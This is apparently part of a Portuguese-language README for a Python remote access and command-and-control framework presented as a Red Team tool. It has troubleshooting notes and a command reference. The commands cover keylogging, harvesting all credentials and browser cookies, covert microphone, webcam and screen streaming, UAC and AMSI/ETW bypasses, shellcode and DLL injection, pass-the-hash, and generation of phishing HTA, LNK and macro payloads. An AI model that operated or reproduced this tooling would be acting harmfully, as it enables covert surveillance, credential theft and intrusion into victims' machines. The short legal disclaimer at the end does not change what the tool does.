O framework precisa de DES para decriptar hashes SAM, mas a biblioteca `cryptography` nao tem DES simples. Solucao: `TripleDES(K, K, K)` = DES simples (truque conhecido).

---

## Troubleshooting

### "Conexao recusada" ao executar o cliente
- Verifique se o servidor esta rodando
- Verifique se o IP e porta estao corretos no `edge(C).py`
- Verifique se o firewall nao esta bloqueando a porta 443
- Teste: `ping <IP_servidor>` da maquina alvo

### SAM hashes retorna erro
- Precisa ser **Administrador** para acessar SAM/SYSTEM
- Execute: `/uac "python edge(C).py"` para re-executar com privilegios

### Mic/Audio nao funciona
- **No alvo:** Precisa ter um microfone conectado/habilitado
- **No servidor:** Precisa ter `sounddevice` e `numpy` instalados
- **Screen stream audio:** Precisa do "Stereo Mix" habilitado no alvo

### Webcam nao funciona
- Precisa ter `opencv-python` instalado no alvo
- A webcam nao pode estar em uso por outro programa

### AMSI bypass nao funciona
- Precisa ser executado no mesmo processo onde vai rodar o PowerShell
- Alguns EDR modernos protegem contra patching em memoria

### Criptografia mostra "PLAIN"
- O handshake ECDH falhou (possivelmente `cryptography` nao esta instalado no alvo)
- Instale: `pip install cryptography` na maquina alvo

### Erro com caracteres especiais no caminho (ex: "Cauã")
- Alguns pacotes pip falham com caracteres nao-ASCII no path do usuario
- Solucao: Instale pacotes wheel (.whl) diretamente, ou use `--target` para instalar em um diretorio sem acentos

---

## Resumo Rapido de Comandos

| Comando | Descricao |
|---------|-----------|
| `/persistence status` | Verifica persistencia |
| `/persistence setup` | Configura persistencia |
| `/keylog start/stop` | Inicia/para keylogger |
| `/keylog dump` | Mostra teclas capturadas |
| `/keylog status` | Status do keylogger |
| `/download "path"` | Baixa arquivo do alvo |
| `/upload "local" "remoto"` | Envia arquivo para o alvo |
| `/sysinfo` | Info completa do sistema |
| `/ps` | Lista processos |
| `/av` | Detecta AV/EDR |
| `/creds` | Coleta TODAS as credenciais |
| `/cookies` | Extrai cookies dos browsers |
| `/privesc` | Verifica vetores de escalacao |
| `/screenshot` | Captura tela |
| `/screenstream start [seg]` | Stream da tela em tempo real |
| `/screenstream stop` | Para o stream |
| `/mic start` | Escuta microfone em tempo real |
| `/mic stop` | Para escuta do microfone |
| `/webcam snap` | Foto da webcam |
| `/webcam stream` | Stream da webcam |
| `/webcam stop` | Para stream da webcam |
| `/clipboard start/stop` | Monitora clipboard |
| `/uac <cmd>` | UAC bypass + executa com admin |
| `/amsi` | Desabilita AMSI + ETW |
| `/inject <pid> <b64>` | Injeta shellcode |
| `/inject_dll <pid> <dll>` | Injeta DLL |
| `/pth <ip> <user> <hash> [cmd]` | Pass-the-Hash |
| `/socks start [port]` | Inicia SOCKS5 proxy |
| `/socks stop` | Para SOCKS5 proxy |
| `/local_scan <base_ip>` | Scan da rede |
| `/phish hta <url>` | Gera payload HTA |
| `/phish lnk <cmd> <nome>` | Gera atalho malicioso |
| `/phish macro` | Gera macro VBA |
| `/report` | Gera relatorio HTML |
| `/autoreport` | Coleta TUDO + gera report completo |
| `cd <path>` | Muda diretorio |
| `/exit` | Volta ao menu |
| `/help` | Mostra ajuda |
| `/clear` | Limpa tela |
| `<qualquer comando>` | Executa como shell |

---

> **AVISO LEGAL:** Este framework foi desenvolvido exclusivamente para uso em operacoes de Red Team autorizadas, com escopo juridico definido. O uso indevido e de inteira responsabilidade do usuario.
